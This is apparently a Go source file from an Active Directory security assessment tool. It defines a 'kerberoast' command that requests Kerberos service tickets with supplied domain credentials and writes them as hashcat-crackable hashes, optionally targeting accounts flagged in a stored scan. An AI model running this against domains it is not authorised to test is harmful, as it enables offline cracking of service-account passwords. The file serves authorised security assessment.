package main

import (
	"fmt"
	"os"
	"strings"

	"github.com/Adarsh-S-R/KeylineAD/internal/kerberoast"
	"github.com/Adarsh-S-R/KeylineAD/internal/model"
	"github.com/Adarsh-S-R/KeylineAD/internal/output"
	"github.com/Adarsh-S-R/KeylineAD/internal/store"
	"github.com/Adarsh-S-R/KeylineAD/internal/term"
	"github.com/spf13/cobra"
)

func kerberoastCmd() *cobra.Command {
	cfg := &model.ScanConfig{}
	var (
		dbPath  string
		scanID  string
		spns    []string
		account string
		outFile string
	)
	cmd := &cobra.Command{
		Use:   "kerberoast",
		Short: "Request service tickets for SPNs and extract hashcat/john-crackable hashes (active, needs domain creds)",
		Long: "Kerberoasting: requests a Kerberos service ticket (TGS-REQ) for each given SPN using the\n" +
			"supplied domain credentials, then prints the still-service-key-encrypted part in\n" +
			"hashcat format (mode 13100 RC4, 19600 AES128, 19700 AES256) for offline cracking.\n" +
			"No special rights are needed - any authenticated account can request a ticket for\n" +
			"any SPN - and nothing here attempts to crack or decrypt a hash itself.\n\n" +
			"Give --spn directly, or --db/--scan-id to pull every SPN kad's own kad-auth-004\n" +
			"(Kerberoastable Accounts) finding already flagged in a stored scan. AES tickets given by\n" +
			"--spn also need --account, the account that owns the SPN: its name salts the AES key.",
		RunE: func(cmd *cobra.Command, args []string) error {
			cmd.SilenceUsage = true
			var targets []kerberoast.Target
			for _, spn := range spns {
				targets = append(targets, kerberoast.Target{SPN: spn, Account: account})
			}
			if scanID != "" {
				fromDB, err := targetsFromScan(dbPath, scanID)
				if err != nil {
					return err
				}
				targets = append(targets, fromDB...)
			}
			if len(targets) == 0 {
				return fmt.Errorf("no SPNs given: pass --spn or --db/--scan-id")
			}
			as := cfg.Username
			if as == "" {
				as = "the user of the ticket"
			}
			term.Printf("[*] Requesting %d service ticket(s) from %s as %s...\n", len(targets), cfg.Domain, as)
			hashes, fails := kerberoast.Roast(cfg, targets)
			for _, f := range fails {
				if f.SPN == "" { // the logon failed, not one ticket
					term.Printf("[-] %v\n", f.Err)
					continue
				}
				term.Printf("[-] %s: %v\n", f.SPN, f.Err)
			}
			if len(hashes) == 0 {
				return fmt.Errorf("no hashes extracted (%d failure(s))", len(fails))
			}
			var out *os.File
			if outFile == "" || outFile == "-" {
				out = os.Stdout
			} else {
				f, err := output.CreatePrivate(outFile)
				if err != nil {
					return fmt.Errorf("create %s: %w", outFile, err)
				}
				defer f.Close()
				out = f
			}
			for _, h := range hashes {
				if _, err := fmt.Fprintln(out, h.Hashcat); err != nil {
					return fmt.Errorf("write %s: %w", outFile, err)
				}
			}
			term.Printf("[+] Extracted %d hash(es), %d failure(s)\n", len(hashes), len(fails))
			return nil
		},
	}
	cmd.Flags().StringVarP(&cfg.Domain, "domain", "d", "", "Target domain FQDN (required)")
	cmd.Flags().StringVarP(&cfg.Server, "server", "s", "", "DC/KDC IP or FQDN (defaults to --domain)")
	cmd.Flags().StringVarP(&cfg.Username, "username", "u", "", "Username to authenticate as (required unless --ccache)")
	cmd.Flags().StringVarP(&cfg.Password, "password", "p", "", "Password")
	cmd.Flags().StringVar(&cfg.CCachePath, "ccache", "", "Kerberos .ccache path (already-authenticated TGT, no password needed)")
	cmd.Flags().StringSliceVar(&spns, "spn", nil, "SPN to request a ticket for (repeatable)")
	cmd.Flags().StringVar(&account, "account", "", "sAMAccountName that owns the --spn values (needed for AES tickets; --scan-id fills it in)")
	cmd.Flags().StringVar(&dbPath, "db", defaultDB(), "SQLite database path, with --scan-id")
	cmd.Flags().StringVar(&scanID, "scan-id", "", "Pull every SPN from this stored scan's kad-auth-004 finding")
	cmd.Flags().StringVarP(&outFile, "output", "o", "", "Write hashes here (default: stdout)")
	_ = cmd.MarkFlagRequired("domain")
	return cmd
}

// targetsFromScan pulls the affected accounts' SPNs and names straight from the stored kad-auth-004
// (Kerberoastable Accounts) finding, so a user doesn't have to re-type what kad already found.
func targetsFromScan(dbPath, scanID string) ([]kerberoast.Target, error) {
	// store.Open creates a missing file, which would leave an empty database behind and hide
	// the real problem behind "no rows in result set".
	if _, err := os.Stat(dbPath); err != nil {
		return nil, fmt.Errorf("open sqlite %s: %w (set --db or KAD_DB to the database that holds scan %s)", dbPath, err, scanID)
	}
	st, err := store.Open(dbPath)
	if err != nil {
		return nil, fmt.Errorf("open sqlite %s: %w", dbPath, err)
	}
	defer st.Close()
	sr, _, _, err := st.GetScan(scanID)
	if err != nil {
		return nil, fmt.Errorf("load scan %s: %w", scanID, err)
	}
	if sr.ScanData == nil {
		return nil, fmt.Errorf("scan %s has no stored scan data", scanID)
	}
	gmsaDNs := map[string]bool{}
	for _, g := range sr.ScanData.GMSAs {
		if g.DN != "" {
			gmsaDNs[strings.ToLower(g.DN)] = true
		}
	}
	seen := map[string]bool{}
	var targets []kerberoast.Target
	for _, a := range sr.ScanData.Accounts {
		if !a.IsEnabled || len(a.SPNs) == 0 || strings.EqualFold(a.SAMAccountName, "krbtgt") {
			continue
		}
		dn := strings.ToLower(a.DN)
		if a.ManagedType != "" || strings.Contains(dn, "cn=managed service accounts,") || gmsaDNs[dn] {
			continue // gMSA, sMSA or dMSA: auto-rotated 240-byte password, never crackable
		}
		for _, spn := range a.SPNs {
			spn = strings.TrimSpace(spn)
			if spn == "" || seen[spn] {
				continue
			}
			seen[spn] = true
			targets = append(targets, kerberoast.Target{SPN: spn, Account: a.SAMAccountName})
		}
	}
	return targets, nil
}
